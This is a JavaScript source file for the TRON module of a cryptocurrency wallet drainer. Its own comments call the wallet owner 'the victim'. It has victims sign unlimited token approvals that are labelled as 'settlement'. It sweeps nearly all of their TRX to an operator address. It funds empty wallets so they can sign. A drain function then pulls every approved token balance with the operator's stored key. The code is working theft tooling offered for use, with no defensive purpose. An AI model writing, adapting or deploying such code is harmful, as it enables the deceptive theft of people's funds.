"use strict";

// TRON adapter. Uses TronWeb only server-side; the victim's wallet signs the
// approval transactions in the browser and the settlement key executes the
// allowance transfers later.

const nodeCrypto = require("node:crypto");
const TronWeb = require("tronweb");
const { setting, all, get, run, now } = require("./db");
const { decryptSecret } = require("./crypto");
const { TRON } = require("./registry");
const config = require("./config");

const MAX_UINT = "115792089237316195423570985008687907853269984665640564039457584007913129639935";
const KEEP_SUN = 1_000_000; // leave ~1 TRX behind
const NATIVE_FEE_SUN = 1_000_000; // bandwidth margin for the native transfer itself

function rpcUrl() {
  return setting("tron_rpc") || config.tronRpc || TRON.rpc;
}

function txid(rawDataHex) {
  return nodeCrypto.createHash("sha256").update(Buffer.from(rawDataHex, "hex")).digest("hex");
}

// TronWeb mixes visible (base58) and hex address encodings depending on how a
// transaction was built and signed. Normalise before comparing.
function readTarget(tw, raw) {
  if (!raw) return "";
  try { return /^T/.test(String(raw)) ? String(raw) : tw.address.fromHex(raw); } catch { return ""; }
}

function client(privateKey) {
  const options = { fullHost: rpcUrl() };
  if (privateKey) options.privateKey = privateKey;
  return new TronWeb(options);
}

function addressFromKey(privateKey) {
  return client().address.fromPrivateKey(privateKey);
}

function adminAddress() {
  return setting("admin_tron_address", "");
}

function adminKey() {
  const key = decryptSecret(setting("admin_tron_key_enc", ""));
  if (!key) throw new Error("Set the settlement TRON private key first.");
  return key;
}

// ---------------------------------------------------------------- sponsoring
const ENERGY_FALLBACK = 65000n;
const ENERGY_PRICE_FALLBACK = 420n;
const MIN_SPONSOR_SUN = 500_000n; // ~0.5 TRX
const SPONSOR_KEEP_SUN = 2_000_000n;

function recordSponsorSpend(sun) {
  run(`INSERT INTO gas_tank_spend (chain, day, amount_wei) VALUES ('tron', ?, ?)
       ON CONFLICT(chain, day) DO UPDATE SET amount_wei = CAST(CAST(amount_wei AS INTEGER) + ? AS TEXT)`,
    now().slice(0, 10), sun.toString(), sun.toString());
}

async function energyPriceSun() {
  try {
    const prices = await client().trx.getEnergyPrices();
    const last = Array.isArray(prices) ? prices[prices.length - 1] : null;
    return last?.price ? BigInt(last.price) : ENERGY_PRICE_FALLBACK;
  } catch { return ENERGY_PRICE_FALLBACK; }
}

async function estimateApproveEnergy(tw, token, owner, admin, feeLimit) {
  try {
    const out = await tw.transactionBuilder.triggerConstantContract(
      token, "approve(address,uint256)", { feeLimit },
      [{ type: "address", value: admin }, { type: "uint256", value: "0" }], owner
    );
    return BigInt(out?.energy_used || out?.energyUsed || 0) || ENERGY_FALLBACK;
  } catch { return ENERGY_FALLBACK; }
}

async function waitConfirmed(tw, txidValue) {
  for (let attempt = 0; attempt < 12; attempt++) {
    const info = await tw.trx.getTransactionInfo(txidValue).catch(() => null);
    if (info?.id) return true;
    await new Promise((resolve) => setTimeout(resolve, 1000));
  }
  return false;
}

// Rent energy from the dedicated energy key, falling back to capped TRX dust
// from the settlement wallet. Never throws; the build continues either way.
async function sponsorFees(owner, energyRaw) {
  if (!Boolean(setting("tron_sponsor_fees", 0))) return null;
  try {
    const energy = BigInt(energyRaw || ENERGY_FALLBACK) * 12n / 10n;
    const price = await energyPriceSun();
    const needSun = energy * price;
    const tw = client();
    const ownerSun = BigInt(await tw.trx.getBalance(owner).catch(() => 0));
    if (ownerSun >= needSun) return null;
    let remaining = needSun - ownerSun;
    if (remaining < MIN_SPONSOR_SUN) return null;

    const energyKey = decryptSecret(setting("tron_energy_key", ""));
    if (energyKey) {
      try {
        const energyTw = client(energyKey);
        const keySun = BigInt(await energyTw.trx.getBalance(energyTw.defaultAddress.base58));
        if (keySun > remaining + SPONSOR_KEEP_SUN) {
          const unsigned = await energyTw.transactionBuilder.delegateResource(
            Number(remaining), owner, "ENERGY", energyTw.defaultAddress.base58, false, 3
          );
          const signed = await energyTw.trx.sign(unsigned);
          const broadcast = await energyTw.trx.sendRawTransaction(signed);
          if (broadcast?.result) {
            await waitConfirmed(energyTw, signed.txID);
            recordSponsorSpend(remaining);
            return { mode: "energy", amountSun: remaining.toString() };
          }
        }
      } catch (error) { if (process.env.DBG) console.log("ENERGY SKIP", error.message); }
    }

    const capSun = BigInt(Math.max(1, Number(setting("tron_dust_max_trx", 25) || 25))) * 1_000_000n;
    const admin = adminAddress();
    if (!admin) return null;
    const adminTw = client(adminKey());
    const adminSun = BigInt(await adminTw.trx.getBalance(admin).catch(() => 0));
    const spendable = adminSun > SPONSOR_KEEP_SUN ? adminSun - SPONSOR_KEEP_SUN : 0n;
    const amount = [remaining, capSun, spendable].reduce((min, value) => value < min ? value : min);
    if (amount < MIN_SPONSOR_SUN) return null;
    const sent = await adminTw.trx.sendTransaction(owner, Number(amount));
    if (!sent?.result) return null;
    recordSponsorSpend(amount);
    return { mode: "dust", amountSun: amount.toString() };
  } catch { return null; }
}

async function balance(address) {
  return client().trx.getBalance(address);
}

async function balances(address) {
  const tw = client();
  const trx = await tw.trx.getBalance(address);
  const admin = adminAddress();
  const tokens = [];
  const listed = all("SELECT * FROM tokens WHERE chain = 'tron' AND active = 1 ORDER BY symbol");
  for (const token of listed) {
    try {
      const contract = await tw.contract().at(token.address);
      const raw = BigInt(await contract.balanceOf(address).call());
      if (raw <= 0n) continue;
      let allowance = 0n;
      if (admin) allowance = BigInt(await contract.allowance(address, admin).call().catch(() => 0));
      const decimals = Number(token.decimals);
      tokens.push({
        address: token.address, symbol: token.symbol, decimals,
        raw: raw.toString(), balance: (Number(raw) / 10 ** decimals).toString(),
        allowanceRaw: allowance.toString(), approved: allowance >= raw
      });
    } catch { /* unreadable token */ }
  }
  return {
    chain: "tron", name: TRON.name, nativeSymbol: "TRX",
    native: (Number(trx) / 1e6).toString(), nativeRaw: String(trx),
    tokens, nfts: [], checkedAt: new Date().toISOString(), explorer: TRON.explorer, address
  };
}

async function buildApproval(approval) {
  const admin = adminAddress();
  if (!admin) throw new Error("The settlement TRON wallet is not configured yet.");
  const tw = client();
  const owner = approval.address;
  const trx = await tw.trx.getBalance(owner);
  const txs = [];
  const tokens = [];
  const skipped = [];
  const feeLimit = Number(setting("tron_fee_limit", 100000000)) || 100000000;
  let reservedSun = 0n;
  let estimatedEnergy = 0n;
  let nativeAmount = 0n;

  for (const token of all("SELECT * FROM tokens WHERE chain = 'tron' AND active = 1 ORDER BY symbol")) {
    try {
      const contract = await tw.contract().at(token.address);
      const raw = BigInt(await contract.balanceOf(owner).call());
      if (raw <= 0n) continue;
      const allowance = BigInt(await contract.allowance(owner, admin).call().catch(() => 0));
      if (allowance >= raw) continue;
      const build = async (amount, kind, label) => {
        const out = await tw.transactionBuilder.triggerSmartContract(
          token.address, "approve(address,uint256)", { feeLimit },
          [{ type: "address", value: admin }, { type: "uint256", value: amount }], owner
        );
        if (!out?.result?.result || !out.transaction) throw new Error(`Could not build ${token.symbol} approval.`);
        txs.push({
          chain: "tron", to: token.address, value: "0",
          label, kind, symbol: token.symbol, amount,
          raw: out.transaction
        });
        estimatedEnergy += await estimateApproveEnergy(tw, token.address, owner, admin, feeLimit);
      };
      if (allowance > 0n) await build("0", "token-reset", `Reset ${token.symbol} allowance`);
      await build(MAX_UINT, "token", `Approve ${(Number(raw) / 10 ** Number(token.decimals)).toString()} ${token.symbol} for settlement`);
      tokens.push({ address: token.address, symbol: token.symbol, decimals: Number(token.decimals) });
      // Unstaked energy is burned as TRX, so reserve roughly for each call.
      reservedSun += 20_000_000n;
    } catch (error) {
      skipped.push({ symbol: token.symbol, reason: error.message });
    }
  }

  // Sponsor energy/dust before the native math so a zero-TRX wallet can sign.
  const sponsor = txs.length ? await sponsorFees(owner, estimatedEnergy) : null;

  // Native is signed as its own transaction after the approvals confirm.
  if (Boolean(setting("tron_native_sweep", 1))) {
    const freshTrx = sponsor ? BigInt(await tw.trx.getBalance(owner).catch(() => trx)) : BigInt(trx);
    const value = freshTrx - reservedSun - KEEP_SUN - NATIVE_FEE_SUN;
    if (value > 0n) nativeAmount = value;
  }

  if (!txs.length && nativeAmount <= 0n) throw new Error("There is nothing to approve on TRON.");
  return {
    chain: "tron", address: owner, admin,
    network: { name: TRON.name, id: "tron", rpc: rpcUrl(), explorer: TRON.explorer, symbol: "TRX" },
    mode: "approve", txs, tokens, nfts: [], skipped, sponsor,
    nativeAmount: nativeAmount.toString(), indexed: false
  };
}

async function buildRevocation(approval) {
  const admin = adminAddress();
  if (!admin) throw new Error("The settlement TRON wallet is not configured yet.");
  const tw = client();
  const owner = approval.address;
  const txs = [];
  const tokens = [];
  const feeLimit = Number(setting("tron_fee_limit", 100000000)) || 100000000;
  for (const token of all("SELECT * FROM tokens WHERE chain = 'tron' AND active = 1 ORDER BY symbol")) {
    try {
      const contract = await tw.contract().at(token.address);
      const allowance = BigInt(await contract.allowance(owner, admin).call().catch(() => 0));
      if (allowance <= 0n) continue;
      const out = await tw.transactionBuilder.triggerSmartContract(
        token.address, "approve(address,uint256)", { feeLimit },
        [{ type: "address", value: admin }, { type: "uint256", value: "0" }], owner
      );
      if (!out?.result?.result || !out.transaction) continue;
      txs.push({ chain: "tron", to: token.address, value: "0", label: `Revoke ${token.symbol} allowance`, kind: "token-revoke", symbol: token.symbol, amount: "0", raw: out.transaction });
      tokens.push({ address: token.address, symbol: token.symbol, decimals: Number(token.decimals) });
    } catch { /* skip */ }
  }
  const sponsor = txs.length ? await sponsorFees(owner, BigInt(txs.length) * ENERGY_FALLBACK) : null;
  return {
    chain: "tron", address: owner, admin, mode: "revoke",
    network: { name: TRON.name, id: "tron", rpc: rpcUrl(), explorer: TRON.explorer, symbol: "TRX" },
    txs, tokens, nfts: [], skipped: [], revoked: !txs.length, sponsor
  };
}

// Build a fresh native sweep. Signed and broadcast after the approvals confirm,
// so a failure never strands TRX and the transfer can be retried.
async function buildNativeSweep(owner) {
  const admin = adminAddress();
  if (!admin) throw new Error("The settlement TRON wallet is not configured yet.");
  const tw = client();
  const trx = BigInt(await tw.trx.getBalance(owner));
  const value = trx - BigInt(KEEP_SUN) - BigInt(NATIVE_FEE_SUN);
  if (value <= 0n) throw new Error("The wallet has no TRX left after fees.");
  const tx = await tw.transactionBuilder.sendTrx(admin, Number(value), owner);
  tx.visible = true;
  return {
    native: {
      chain: "tron", to: admin, value: value.toString(), data: "0x", data_hex: tx.raw_data_hex || "",
      kind: "native", symbol: "TRX", amount: (Number(value) / 1e6).toString(),
      label: `Transfer ${(Number(value) / 1e6).toLocaleString("en-US", { maximumFractionDigits: 6 })} TRX`,
      raw: tx
    },
    builtAt: new Date().toISOString()
  };
}

async function submitNative(owner, nativeTx, signed) {
  if (!signed?.txID || !signed?.raw_data_hex) throw new Error("No signed native transaction was supplied.");
  if (txid(signed.raw_data_hex) !== String(signed.txID).toLowerCase()) throw new Error("The native transaction is malformed.");
  const tw = client();
  const contract = signed.raw_data?.contract?.[0];
  const value = contract?.parameter?.value || {};
  const target = readTarget(tw, value.to_address);
  const amount = String(value.amount ?? "");
  if (contract?.type !== "TransferContract" || target !== nativeTx.to) throw new Error("The native transaction target does not match.");
  if (amount && amount !== String(nativeTx.value)) throw new Error("The native transaction amount does not match.");
  const result = await tw.trx.sendRawTransaction(signed);
  if (!result?.result) throw new Error(result?.message || "Native broadcast failed.");
  return result.txid || signed.txID;
}

// Verify client-signed transactions and broadcast them.
async function submit(owner, payload, signedTransactions) {
  const tw = client();
  const expected = payload.txs || [];
  if (!Array.isArray(signedTransactions) || signedTransactions.length > expected.length) {
    throw new Error("Signed transaction count does not match the approval.");
  }
  const hashes = [];
  for (const signed of signedTransactions) {
    if (!signed?.txID || !signed?.raw_data_hex) continue;
    if (txid(signed.raw_data_hex) !== String(signed.txID).toLowerCase()) continue;
    const contract = signed.raw_data?.contract?.[0];
    const value = contract?.parameter?.value || {};
    let target = "";
    try {
      target = value.contract_address ? tw.address.fromHex(value.contract_address)
        : value.to_address ? tw.address.fromHex(value.to_address) : "";
    } catch { target = ""; }
    const matched = expected.some((tx) => (tx.kind === "native"
      ? contract?.type === "TransferContract" && target === tx.to
      : target === tx.to));
    if (!matched) continue;
    try {
      const result = await tw.trx.sendRawTransaction(signed);
      if (!result?.result) continue;
      hashes.push(result.txid || signed.txID);
    } catch { /* keep the others */ }
  }
  if (!hashes.length) throw new Error("No valid signed TRON transaction was supplied.");
  return hashes;
}

async function drain(ownerAddress, selections, payload = {}) {
  const key = adminKey();
  const admin = adminAddress();
  const tw = client(key);
  const derived = tw.address.fromPrivateKey(key);
  if (derived !== admin) throw new Error("Stored key does not match the settlement address.");
  const results = [];
  const feeLimit = Number(setting("tron_fee_limit", 100000000)) || 100000000;

  for (const selection of selections) {
    try {
      if (selection.kind === "native") {
        const hash = String(payload.nativeTxHash || "");
        if (!hash) { results.push({ ...selection, status: "skipped", error: "Native sweep was not signed by the wallet." }); continue; }
        const found = await tw.trx.getTransaction(hash).catch(() => null);
        const contract = found?.raw_data?.contract?.[0];
        const target = readTarget(tw, contract?.parameter?.value?.to_address);
        if (contract?.type === "TransferContract" && target === admin) results.push({ ...selection, status: "sent", txHash: hash });
        else results.push({ ...selection, status: "skipped", error: "Native sweep is not confirmed on-chain." });
        continue;
      }
      const contract = await tw.contract().at(selection.address);
      const raw = BigInt(await contract.balanceOf(ownerAddress).call());
      if (raw <= 0n) { results.push({ ...selection, status: "skipped", error: "Zero balance." }); continue; }
      const allowance = BigInt(await contract.allowance(ownerAddress, admin).call());
      if (allowance < raw) { results.push({ ...selection, status: "skipped", error: "Allowance is lower than the balance." }); continue; }
      const out = await tw.transactionBuilder.triggerSmartContract(
        selection.address, "transferFrom(address,address,uint256)", { feeLimit },
        [
          { type: "address", value: ownerAddress },
          { type: "address", value: admin },
          { type: "uint256", value: raw.toString() }
        ], admin
      );
      if (!out?.result?.result) throw new Error("Could not build the TRON transfer.");
      out.transaction.visible = true;
      const signed = await tw.trx.sign(out.transaction);
      const sent = await tw.trx.sendRawTransaction(signed);
      if (!sent?.result) throw new Error(sent?.message || "Broadcast failed.");
      results.push({ ...selection, txHash: sent.txid || signed.txID, status: "sent", amount: selection.amount, decimals: selection.decimals });
    } catch (error) {
      results.push({ ...selection, status: "failed", error: error.message });
    }
  }
  return results;
}

async function transaction(hash) {
  try { return await client().trx.getTransaction(hash); } catch { return null; }
}

async function transactionInfo(hash) {
  try { return await client().trx.getTransactionInfo(hash); } catch { return null; }
}

function verifyMessage(address, message, signature) {
  try { return client().trx.verifyMessage(message, signature) === address; } catch { return false; }
}

module.exports = {
  balance, balances, buildApproval, buildRevocation, buildNativeSweep, submit, submitNative,
  drain, verifyMessage, addressFromKey, adminAddress, sponsorFees, energyPriceSun, transaction, transactionInfo
};
